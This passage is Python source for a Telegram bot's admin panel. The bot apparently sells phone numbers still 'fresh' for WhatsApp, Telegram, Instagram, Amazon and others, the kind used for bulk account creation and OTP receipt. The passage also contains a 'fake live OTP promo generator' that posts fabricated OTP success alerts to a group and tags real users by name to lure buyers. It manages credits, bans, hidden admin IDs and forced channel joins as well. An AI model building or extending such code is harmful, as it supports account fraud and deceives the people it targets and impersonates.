                )
                
                lines = [hdr]
                all_app_keys = [a["key"] for a in APP_CONFIGS] + list(CUSTOM_APPS.keys())
                for ak in all_app_keys:
                    info = summary.get(ak, {})
                    aname = info.get("name", ak)
                    aeid, achar = APP_EMOJIS.get(ak, ("5474348994605891991", "📱"))
                    fc = info.get("fresh_count", 0)
                    uc = info.get("used_count", 0)
                    lines.append(
                        f'<tg-emoji emoji-id="{aeid}">{achar}</tg-emoji> <b>{aname}:</b>\n'
                        f'   🟢 <b>Not Logged In (Fresh):</b> <code>{fc}</code> numbers\n'
                        f'   🔴 <b>Logged In (Used):</b> <code>{uc}</code> numbers\n'
                    )
                lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n🔍 <i>Tap any app below to view available fresh numbers:</i>")
                
                kb_rows = [
                    [
                        InlineKeyboardButton(f"🚀 Telegram ({summary.get('telegram', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:telegram:0", icon_custom_emoji_id="5866355487255039002"),
                        InlineKeyboardButton(f"💩 WhatsApp ({summary.get('whatsapp', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:whatsapp:0", icon_custom_emoji_id="5935973359480213803")
                    ],
                    [
                        InlineKeyboardButton(f"🌐 Instagram ({summary.get('instagram', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:instagram:0", icon_custom_emoji_id="4990082283701535678"),
                        InlineKeyboardButton(f"🛒 Amazon ({summary.get('amazon', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:amazon:0", icon_custom_emoji_id="5323624199753842832")
                    ],
                    [
                        InlineKeyboardButton(f"🥱 MyJio ({summary.get('myjio_hotstar', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:myjio_hotstar:0", icon_custom_emoji_id="6111501538927053822"),
                        InlineKeyboardButton(f"💎 Blinkit ({summary.get('blinkit', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:blinkit:0", icon_custom_emoji_id="6244241334320762892")
                    ],
                    [
                        InlineKeyboardButton("🔄 Refresh Live Status", callback_data="admin_app_status:scan", icon_custom_emoji_id="5208748315805499400"),
                        InlineKeyboardButton("🗑 Reset Used List", callback_data="admin_app_status:reset_menu", icon_custom_emoji_id="5967619945532494648")
                    ],
                    [
                        InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
                    ]
                ]
                await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(kb_rows))
                return

            if sub.startswith("view:"):
                parts = sub.split(":")
                target_app = parts[1]
                page = int(parts[2]) if len(parts) > 2 else 0
                
                _, _, summary = get_app_login_status_summary()
                app_info = summary.get(target_app, {})
                aname = app_info.get("name", target_app)
                aeid, achar = APP_EMOJIS.get(target_app, ("5474348994605891991", "📱"))
                fresh_list = app_info.get("fresh_numbers", [])
                
                PAGE_SZ = 10
                total_pages = max(1, (len(fresh_list) + PAGE_SZ - 1) // PAGE_SZ)
                page = max(0, min(page, total_pages - 1))
                page_items = fresh_list[page * PAGE_SZ : (page + 1) * PAGE_SZ]
                
                txt_lines = [
                    "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>",
                    f"<b>┃ {achar} {aname.upper()} FRESH NUMBERS ┃</b>",
                    "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>",
                    f'<tg-emoji emoji-id="{aeid}">{achar}</tg-emoji> <b>Service:</b> {aname}',
                    f"🟢 <b>Status:</b> <b>NOT LOGGED IN (100% Fresh for {aname})</b>",
                    f"📊 <b>Total Available:</b> <code>{len(fresh_list)}</code> numbers",
                    f"📄 <b>Page:</b> <code>{page+1} / {total_pages}</code>",
                    "━━━━━━━━━━━━━━━━━━━━━━━━━"
                ]
                
                kb_rows = []
                for idx, (num, dev) in enumerate(page_items, start=page * PAGE_SZ + 1):
                    op = dev.get_operator(num=num) if hasattr(dev, "get_operator") else ""
                    if not op: op = detect_carrier_from_number(num)
                    if not op: op = "Active SIM"
                    txt_lines.append(f"{idx}. <code>{num}</code> — <i>{op} ({dev.name})</i>")
                    if idx <= page * PAGE_SZ + 2:
                        kb_rows.append([InlineKeyboardButton(f"Copy: {num}", callback_data=f"cp:{num}", icon_custom_emoji_id="6071083332576218598")])
                
                txt_lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n<i>Click any number above to copy, or use buttons below:</i>")
                
                nav_row = []
                if page > 0:
                    nav_row.append(InlineKeyboardButton("⬅️ Prev", callback_data=f"admin_app_status:view:{target_app}:{page-1}"))
                nav_row.append(InlineKeyboardButton(f"{page+1}/{total_pages}", callback_data="noop"))
                if page < total_pages - 1:
                    nav_row.append(InlineKeyboardButton("Next ➡️", callback_data=f"admin_app_status:view:{target_app}:{page+1}"))
                if nav_row:
                    kb_rows.append(nav_row)
                    
                kb_rows.append([
                    InlineKeyboardButton("🔙 Back to App Status", callback_data="admin_app_status:overview"),
                    InlineKeyboardButton("🏠 Admin Panel", callback_data="admin_refresh")
                ])
                
                await safe_edit(query, "\n".join(txt_lines), reply_markup=InlineKeyboardMarkup(kb_rows))
                return

            if sub == "reset_menu":
                text_reset = (
                    "🗑 <b>RESET USED NUMBERS LIST</b>\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "Select which app's used numbers set you want to clear:\n\n"
                    "⚠️ <i>Resetting will mark numbers as fresh/unused again for that app.</i>"
                )
                kb_reset = [
                    [
                        InlineKeyboardButton("Reset Telegram Used", callback_data="admin_app_status:do_reset:telegram"),
                        InlineKeyboardButton("Reset WhatsApp Used", callback_data="admin_app_status:do_reset:whatsapp")
                    ],
                    [
                        InlineKeyboardButton("Reset Instagram Used", callback_data="admin_app_status:do_reset:instagram"),
                        InlineKeyboardButton("Reset Amazon Used", callback_data="admin_app_status:do_reset:amazon")
                    ],
                    [
                        InlineKeyboardButton("⚠️ Reset ALL Apps Used", callback_data="admin_app_status:do_reset:all", style="danger")
                    ],
                    [
                        InlineKeyboardButton("🔙 Back to App Status", callback_data="admin_app_status:overview")
                    ]
                ]
                await safe_edit(query, text_reset, reply_markup=InlineKeyboardMarkup(kb_reset))
                return

            if sub.startswith("do_reset:"):
                app_to_reset = sub.split(":", 1)[1]
                if app_to_reset == "all":
                    for ak in list(USED_APP_NUMBERS.keys()):
                        USED_APP_NUMBERS[ak] = set()
                    await save_data_async()
                    await query.answer("✅ All apps used numbers list cleared!", show_alert=True)
                else:
                    USED_APP_NUMBERS[app_to_reset] = set()
                    await save_data_async()
                    await query.answer(f"✅ {APP_NAMES.get(app_to_reset, app_to_reset)} used numbers cleared!", show_alert=True)
                
                total_valid_numbers, online_dev_count, summary = get_app_login_status_summary()
                hdr = (
                    "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
                    "<b>┃   📱 NUMBERS APP LOGIN STATUS  ┃</b>\n"
                    "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
                    f"📞 <b>Total Active Numbers :</b> <code>{total_valid_numbers}</code>\n"
                    f"🟢 <b>Online Working Phones:</b> <code>{online_dev_count}</code>\n"
                    "<i>Live tracking of which numbers are Fresh (Never Logged In) vs Logged In / Used for each app:</i>\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                )
                lines = [hdr]
                all_app_keys = [a["key"] for a in APP_CONFIGS] + list(CUSTOM_APPS.keys())
                for ak in all_app_keys:
                    info = summary.get(ak, {})
                    aname = info.get("name", ak)
                    aeid, achar = APP_EMOJIS.get(ak, ("5474348994605891991", "📱"))
                    fc = info.get("fresh_count", 0)
                    uc = info.get("used_count", 0)
                    lines.append(
                        f'<tg-emoji emoji-id="{aeid}">{achar}</tg-emoji> <b>{aname}:</b>\n'
                        f'   🟢 <b>Not Logged In (Fresh):</b> <code>{fc}</code> numbers\n'
                        f'   🔴 <b>Logged In (Used):</b> <code>{uc}</code> numbers\n'
                    )
                lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━\n🔍 <i>Tap any app below to view available fresh numbers:</i>")
                kb_rows = [
                    [
                        InlineKeyboardButton(f"🚀 Telegram ({summary.get('telegram', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:telegram:0", icon_custom_emoji_id="5866355487255039002"),
                        InlineKeyboardButton(f"💩 WhatsApp ({summary.get('whatsapp', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:whatsapp:0", icon_custom_emoji_id="5935973359480213803")
                    ],
                    [
                        InlineKeyboardButton(f"🌐 Instagram ({summary.get('instagram', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:instagram:0", icon_custom_emoji_id="4990082283701535678"),
                        InlineKeyboardButton(f"🛒 Amazon ({summary.get('amazon', {}).get('fresh_count', 0)})", callback_data="admin_app_status:view:amazon:0", icon_custom_emoji_id="5323624199753842832")
                    ],
                    [
                        InlineKeyboardButton("🔄 Refresh Live Status", callback_data="admin_app_status:scan", icon_custom_emoji_id="5208748315805499400"),
                        InlineKeyboardButton("🗑 Reset Used List", callback_data="admin_app_status:reset_menu", icon_custom_emoji_id="5967619945532494648")
                    ],
                    [
                        InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")
                    ]
                ]
                await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(kb_rows))
                return

        if data == "admin_firebase_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            t_fb, k_fb = build_admin_firebase_menu(bot_token)
            await safe_edit(query, t_fb, reply_markup=k_fb)
            return

        if data == "admin_credit_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            t_cr, k_cr = build_admin_credit_menu(bot_token)
            await safe_edit(query, t_cr, reply_markup=k_cr)
            return

        if data == "admin_stats_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            t_st, k_st = build_admin_stats_menu(bot_token)
            await safe_edit(query, t_st, reply_markup=k_st)
            return

        if data == "admin_users_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            t_us, k_us = build_admin_users_menu(bot_token)
            await safe_edit(query, t_us, reply_markup=k_us)
            return

        if data == "admin_refresh" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            pending_action.pop(chat_id, None)
            await safe_edit(query, admin_panel_text(bot_token), reply_markup=admin_keyboard(bot_token))
            return

        if data == "admin_top_referrals" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            pending_action.pop(chat_id, None)
            text_top, kb_top = build_admin_top_referrals_view(bot_token)
            await safe_edit(query, text_top, reply_markup=kb_top)
            return

        if data == "admin_toggle_free_mode" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            FREE_BOT_MODE = not FREE_BOT_MODE
            await save_data_async()
            status_text = "ENABLED ✅ (3 Free Devices/Day, 30 Mins Access)" if FREE_BOT_MODE else "DISABLED ❌ (Paid Mode)"
            await query.answer(f"Free Bot Mode: {status_text}", show_alert=True)
            await safe_edit(query, admin_panel_text(bot_token), reply_markup=admin_keyboard(bot_token))
            return
            
        # ═══════════════════════════════════════════════════════
        #  ADD FIREBASE URL - ADMIN FEATURE
        # ═══════════════════════════════════════════════════════
        if data == "admin_add_firebase" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            pending_action[chat_id] = {"action": "add_firebase_main"}
            await safe_edit(query, 
                "➕ <b>ADD FIREBASE DATABASES</b>\n━━━━━━━━━━━━━━━━━━\n"
                "1️⃣ <b>Send direct text</b> (one URL per line):\n"
                "<code>https://project-default-rtdb.firebaseio.com</code>\n"
                "Or: <code>Name: https://...</code>\n\n"
                "2️⃣ <b>Send .txt File</b>:\n"
                "Send a .txt file with Firebase URLs here to auto-import!\n\n"
                "❌ Cancel: /cancel", 
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_refresh")]]))
            return
            
        if data == "add_custom_db":
            await query.answer("Disabled", show_alert=True)
            return

        if data in ("admin_force_join", "admin_toggle_features") and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            pending_action.pop(chat_id, None)
            status = "ON 🟢" if FORCE_JOIN_ENABLED else "OFF 🔴"
            text_fj = f"🔗 <b>FORCE JOIN SETTINGS</b>\n━━━━━━━━━━━━━━━━━━\nStatus: <b>{status}</b>\nTotal Channels: <b>{len(FORCE_JOIN_CHANNELS)}</b>\n\n"
            if FORCE_JOIN_CHANNELS:
                for i, ch in enumerate(FORCE_JOIN_CHANNELS, 1):
                    ch_type = ch.get("type", "public").capitalize()
                    name = html.escape(ch.get("name", "Channel"))
                    text_fj += f"• <b>{i}. {name}</b> ({ch_type})\n"
            else:
                text_fj += "<i>No channels added yet.</i>\n"

            kb_rows = [
                [InlineKeyboardButton("Add Public Channel", callback_data="fj_add_public"), InlineKeyboardButton("Add Private Channel", callback_data="fj_add_private")],
                [InlineKeyboardButton("Channels List & Remove", callback_data="fj_list"), InlineKeyboardButton(f"🔄 Toggle ({'ON' if FORCE_JOIN_ENABLED else 'OFF'})", callback_data="fj_toggle")],
                [InlineKeyboardButton("Preview Verification Prompt", callback_data="fj_preview")]
            ]
            if FORCE_JOIN_CHANNELS:
                kb_rows.append([InlineKeyboardButton("Remove All Channels", callback_data="fj_del_all")])
            kb_rows.append([InlineKeyboardButton("Back to Admin", callback_data="admin_refresh")])
            await safe_edit(query, text_fj, reply_markup=InlineKeyboardMarkup(kb_rows))
            return

        if data == "fj_preview" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            await query.answer("👁 Showing verification prompt preview...")
            await send_join_prompt(update, is_main_bot)
            return

        if data == "fj_toggle" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            pending_action.pop(chat_id, None)
            globals()['FORCE_JOIN_ENABLED'] = not FORCE_JOIN_ENABLED
            await save_data_async()
            await query.answer(f"Force Join {'ENABLED ✅' if FORCE_JOIN_ENABLED else 'DISABLED 🔴'}")
            status = "ON 🟢" if FORCE_JOIN_ENABLED else "OFF 🔴"
            text_fj = f"🔗 <b>FORCE JOIN SETTINGS</b>\n━━━━━━━━━━━━━━━━━━\nStatus: <b>{status}</b>\nTotal Channels: <b>{len(FORCE_JOIN_CHANNELS)}</b>\n\n"
            if FORCE_JOIN_CHANNELS:
                for i, ch in enumerate(FORCE_JOIN_CHANNELS, 1):
                    ch_type = ch.get("type", "public").capitalize()
                    name = html.escape(ch.get("name", "Channel"))
                    text_fj += f"• <b>{i}. {name}</b> ({ch_type})\n"
            else:
                text_fj += "<i>No channels added yet.</i>\n"

            kb_rows = [
                [InlineKeyboardButton("Add Public Channel", callback_data="fj_add_public"), InlineKeyboardButton("Add Private Channel", callback_data="fj_add_private")],
                [InlineKeyboardButton("Channels List & Remove", callback_data="fj_list"), InlineKeyboardButton(f"🔄 Toggle ({'ON' if FORCE_JOIN_ENABLED else 'OFF'})", callback_data="fj_toggle")],
                [InlineKeyboardButton("Preview Verification Prompt", callback_data="fj_preview")]
            ]
            if FORCE_JOIN_CHANNELS:
                kb_rows.append([InlineKeyboardButton("Remove All Channels", callback_data="fj_del_all")])
            kb_rows.append([InlineKeyboardButton("Back to Admin", callback_data="admin_refresh")])
            await safe_edit(query, text_fj, reply_markup=InlineKeyboardMarkup(kb_rows))
            return

        if data == "fj_add_public" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            pending_action[chat_id] = {"action": "fj_add_public"}
            await safe_edit(query,
                "➕ <b>ADD PUBLIC CHANNEL</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Send public channel username or link below:\n\n"
                "• <code>@mychannel</code>\n"
                "• <code>https://t.me/mychannel</code>\n"
                "• <code>My Channel | @mychannel</code>\n\n"
                "Or command: <code>/addchannel @mychannel</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_force_join")]]))
            return

        if data == "fj_add_private" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            pending_action[chat_id] = {"action": "fj_add_private"}
            await safe_edit(query,
                "➕ <b>ADD PRIVATE CHANNEL</b>\n━━━━━━━━━━━━━━━━━━\n"
                f"1. Make sure @{ctx.bot.username} is added as an <b>Administrator</b> in your private channel.\n\n"
                "2. <b>Send any of the following:</b>\n"
                "• <b>Option A (Easiest):</b> Simply <b>forward any post</b> from your private channel here!\n"
                "• <b>Option B:</b> <code>Channel Name | InviteLink | ChatID</code>\n"
                "  <i>(Example: <code>NeoLeaks | https://t.me/+... | -100xxxxxxxxxx</code>)</i>\n"
                "• <b>Option C:</b> Just the Chat ID: <code>-100xxxxxxxxxx</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_force_join")]]))
            return

        if data == "fj_list" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            pending_action.pop(chat_id, None)
            text_fj, kb_fj = render_force_join_list()
            await safe_edit(query, text_fj, reply_markup=kb_fj)
            return

        if data.startswith("fj_del:") and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            target_id = data.split(":", 1)[1]
            removed = None
            for idx, ch in enumerate(FORCE_JOIN_CHANNELS):
                if ch.get("id") == target_id:
                    removed = FORCE_JOIN_CHANNELS.pop(idx)
                    break
            if removed:
                await save_data_async()
                await query.answer(f"✅ Removed: {removed.get('name', 'Channel')}", show_alert=True)
            else:
                await query.answer("⚠️ Channel not found or already removed.", show_alert=True)
            text_fj, kb_fj = render_force_join_list()
            await safe_edit(query, text_fj, reply_markup=kb_fj)
            return

        if data == "fj_del_all" and (is_admin or chat_id in ADMIN_IDS) and is_main_bot:
            if not FORCE_JOIN_CHANNELS:
                await query.answer("No channels to remove.", show_alert=True)
                return
            count = len(FORCE_JOIN_CHANNELS)
            FORCE_JOIN_CHANNELS.clear()
            await save_data_async()
            await query.answer(f"✅ Removed all {count} channels!", show_alert=True)
            text_fj, kb_fj = render_force_join_list()
            await safe_edit(query, text_fj, reply_markup=kb_fj)
            return

        if data == "admin_users" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            if not users_db:
                await query.answer("No users found.", show_alert=True)
                return
            lines = ["👥 <b>User List (Top 50)</b>\n━━━━━━━━━━━━━━━━━━\n"]
            for i, (uid, info) in enumerate(list(users_db.items())[:50], 1):
                icon = "🚫" if info.get("banned") else ("✅" if info.get("verified") else "⏳")
                bots_cnt = max(info.get("bots_created", 0), sum(1 for c in CLONES.values() if str(c.get("creator")) == str(uid)))
                refs = info.get("referrals", 0)
                cr = info.get("coins", 0)
                lines.append(f"{i}. {icon} {user_display(info)}\n   ID: <code>{uid}</code> | Refs: <b>{refs}</b> | Bots: <b>{bots_cnt}</b> | Cr: <b>{cr}</b>")
            text = "\n".join(lines)
            if len(text) > 4000: text = text[:4000] + "\n\n...[more users]"
            text += (
                "\n\n💡 <b>Admin Actions:</b>\n"
                "• Search & Manage User: <code>/user USER_ID</code>\n"
                "• Clear Referrals: <code>/clearref USER_ID</code>\n"
                "• Set Referrals: <code>/setref USER_ID COUNT</code>\n"
                "• Clear Credits: <code>/clearcredit USER_ID</code>\n"
                "• Add Credits: <code>/addrupees USER_ID AMOUNT</code>"
            )
            users_kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🔍 Search User by ID", callback_data="admin_search_user", style="primary")],
                [InlineKeyboardButton("Clear Referrals", callback_data="admin_clear_user_ref_menu", style="danger"), InlineKeyboardButton("Clear Credit", callback_data="admin_clearcredit", style="danger")],
                [InlineKeyboardButton("Ban User", callback_data="admin_ban_user", style="danger"), InlineKeyboardButton("Unban User", callback_data="admin_unban_user", style="primary")],
                [InlineKeyboardButton("Give Rupees", callback_data="admin_givecredit", style="primary"), InlineKeyboardButton("Back to Admin", callback_data="admin_refresh")]
            ])
            await safe_edit(query, text, reply_markup=users_kb)
            return

        if data == "admin_clear_user_ref_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "clear_user_ref"}
            await safe_edit(query,
                "❌ <b>CLEAR USER REFERRALS (RESET TO 0)</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Send target numeric <b>USER_ID</b> to clear / remove all their referrals:\n\n"
                "Example:\n<code>8398664030</code>\n\n"
                "Or command:\n<code>/clearref USER_ID</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to User List", callback_data="admin_users"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data == "admin_search_user" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "search_user_id"}
            await safe_edit(query,
                "🔍 <b>SEARCH USER BY ID</b>\n━━━━━━━━━━━━━━━━━━\n"
                "Send target numeric <b>USER_ID</b> to inspect their Referrals, Bots Created, Balance and manage them:\n\n"
                "Example:\n<code>8398664030</code>\n\n"
                "Or command:\n<code>/user USER_ID</code>\n\n"
                "❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to User List", callback_data="admin_users"), InlineKeyboardButton("Admin Panel", callback_data="admin_refresh")]]))
            return

        if data.startswith("adm_clearref:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            tid = int(data.split(":")[1])
            u_rec = all_users.get(tid) or all_users.get(str(tid))
            if u_rec:
                u_rec["referrals"] = 0
                await save_data_async()
                await query.answer(f"✅ Cleared referrals for user {tid}!", show_alert=True)
                t_card, k_card = render_admin_user_card(tid)
                await safe_edit(query, t_card, reply_markup=k_card)
            else:
                await query.answer("❌ User not found.", show_alert=True)
            return

        if data.startswith("adm_setref_p:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            tid = int(data.split(":")[1])
            pending_action[chat_id] = {"action": "set_user_ref", "target_id": tid}
            await safe_edit(query,
                f"✏️ <b>SET REFERRALS FOR USER {tid}</b>\n━━━━━━━━━━━━━━━━━━\n"
                f"Send the new referral count for user <code>{tid}</code>:\n\n"
                f"Example: <code>10</code> or <code>0</code>\n\n"
                f"❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back", callback_data=f"adm_viewuser:{tid}")]]))
            return

        if data.startswith("adm_clearcredit_u:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            tid = int(data.split(":")[1])
            u_rec = all_users.get(tid) or all_users.get(str(tid))
            if u_rec:
                u_rec["coins"] = 0
                await save_data_async()
                await query.answer(f"✅ Cleared credits for user {tid}!", show_alert=True)
                t_card, k_card = render_admin_user_card(tid)
                await safe_edit(query, t_card, reply_markup=k_card)
            else:
                await query.answer("❌ User not found.", show_alert=True)
            return

        if data.startswith("adm_setcredit_p:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            tid = int(data.split(":")[1])
            pending_action[chat_id] = {"action": "set_user_credit", "target_id": tid}
            await safe_edit(query,
                f"💰 <b>SET CREDITS FOR USER {tid}</b>\n━━━━━━━━━━━━━━━━━━\n"
                f"Send the new credit amount for user <code>{tid}</code>:\n\n"
                f"Example: <code>50</code>\n\n"
                f"❌ Cancel: /cancel",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back", callback_data=f"adm_viewuser:{tid}")]]))
            return

        if data.startswith("adm_toggleban:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            tid = int(data.split(":")[1])
            u_rec = all_users.get(tid) or all_users.get(str(tid))
            if u_rec:
                cur_ban = u_rec.get("banned", False)
                u_rec["banned"] = not cur_ban
                await save_data_async()
                st = "banned" if u_rec["banned"] else "unbanned"
                await query.answer(f"User {tid} {st}!", show_alert=True)
                t_card, k_card = render_admin_user_card(tid)
                await safe_edit(query, t_card, reply_markup=k_card)
            else:
                await query.answer("❌ User not found.", show_alert=True)
            return

        if data.startswith("adm_viewuser:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            tid = int(data.split(":")[1])
            t_card, k_card = render_admin_user_card(tid)
            await safe_edit(query, t_card, reply_markup=k_card)
            return

        if data == "admin_broadcast" and (is_admin or chat_id in ADMIN_IDS):
            pending_action[chat_id] = {"action": "broadcast_msg"}
            bc_prompt = (
                "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
                f'<b>┃    <tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> PREMIUM BROADCAST   ┃</b>\n'
                "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
                "Send or Forward <b>ANY</b> message to broadcast:\n"
                "• Text / Posts with Premium Emojis\n"
                "• Photos, Videos & Media with Captions\n"
                "• Forwarded Posts from Channels\n"
                "• Buttons & Formatted Text\n\n"
                "<i>It will be delivered same-to-same to all users.</i>\n\n"
                "❌ To cancel, click below or send /cancel"
            )
            await safe_edit(query, 
                bc_prompt, 
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel Broadcast", callback_data="admin_refresh")]]))
            return

        if data == "admin_gift_coins":
            await query.answer("Disabled", show_alert=True)
            return

        if data == "admin_fake_otp_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            text = (
                f'<tg-emoji emoji-id="5215565820473684787">🏫</tg-emoji> <b>FAKE LIVE OTP PROMO GENERATOR</b>\n'
                f'━━━━━━━━━━━━━━━━━━\n'
                f'Select an app to broadcast a fake live OTP alert to the log group (<code>{OTP_LOG_GROUP_ID}</code>):\n\n'
                f'• Random masked numbers every time (e.g. <code>+91 63**86</code>)\n'
                f'• OTP with 3 numbers hidden\n'
                f'• Real user name tagged with user ID link\n'
                f'• Attached with [🥷 <b>GetNumber</b>] button\n\n'
                f'👇 <i>Tap an app below to continue:</i>'
            )
            await safe_edit(query, text, reply_markup=build_fake_otp_app_keyboard())
            return

        if data.startswith("admin_fake_app:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            app_key = data.split(":", 1)[1]
            app_name = APP_NAMES.get(app_key, app_key.title())
            app_eid, app_char = APP_EMOJIS.get(app_key, ("5330348752739779452", "📸"))

            pending_action[chat_id] = {
                "action": "fake_otp_userid",
                "app_key": app_key,
                "app_name": app_name
            }

            quick_kb = InlineKeyboardMarkup([
                [
                    InlineKeyboardButton(f"Tag Me ({chat_id})", callback_data=f"admin_fake_do:{app_key}:{chat_id}"),
                    InlineKeyboardButton("Random User", callback_data=f"admin_fake_do:{app_key}:random")
                ],
                [
                    InlineKeyboardButton("Cancel", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5967619945532494648")
                ]
            ])

            prompt = (
                f'<tg-emoji emoji-id="{app_eid}">{app_char}</tg-emoji> <b>Selected App: {app_name}</b>\n'
                f'━━━━━━━━━━━━━━━━━━\n'
                f'👤 <b>Enter User ID to tag in promo message:</b>\n\n'
                f'• Send any Telegram User ID (e.g. <code>{chat_id}</code>)\n'
                f'• Send Username (e.g. <code>@CxcMod</code>)\n'
                f'• The bot will fetch their real name and tag them.\n\n'
                f'<i>Or tap a quick option below:</i>'
            )
            await safe_edit(query, prompt, reply_markup=quick_kb)
            return

        if data.startswith("admin_fake_do:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            parts = data.split(":")
            app_key = parts[1]
            target_in = parts[2]
            app_name = APP_NAMES.get(app_key, app_key.title())
            pending_action.pop(chat_id, None)

            await query.answer("⏳ Sending Live OTP Promo...", show_alert=False)
            ok, res_text = await execute_fake_otp_promo(ctx.bot, chat_id, app_key, app_name, target_in)
            kb_done = InlineKeyboardMarkup([
                [InlineKeyboardButton("Send Another Promo", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5215565820473684787")],
                [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
            ])
            await safe_edit(query, res_text, reply_markup=kb_done)
            return

        if data == "leaderboard_refresh":
            text_lb, kb_lb = build_leaderboard_text_and_kb(bot_token, chat_id)
            await safe_edit(query, text_lb, reply_markup=kb_lb)
            await query.answer("✅ Leaderboard refreshed!", show_alert=False)
            return

        if data == "admin_services_stock" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            await safe_edit(query, admin_services_stock_text(), reply_markup=build_admin_services_stock_keyboard())
            return

        if data.startswith("admin_toggle_stock:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            app_to_toggle = data.split(":", 1)[1]
            app_n = APP_NAMES.get(app_to_toggle, app_to_toggle)
            if app_to_toggle in DISABLED_APPS:
                DISABLED_APPS.remove(app_to_toggle)
                ans_msg = f"✅ {app_n} is now ENABLED! Numbers in stock."
            else:
                DISABLED_APPS.add(app_to_toggle)
                ans_msg = f"🔴 {app_n} is now DISABLED! Marked Out of Stock."
            await save_data_async()
            await query.answer(ans_msg, show_alert=True)
            await safe_edit(query, admin_services_stock_text(), reply_markup=build_admin_services_stock_keyboard())
            return

        if data == "admin_stock_enable_all" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            DISABLED_APPS.clear()
            await save_data_async()
            await query.answer("✅ All services ENABLED and marked In Stock!", show_alert=True)
            await safe_edit(query, admin_services_stock_text(), reply_markup=build_admin_services_stock_keyboard())
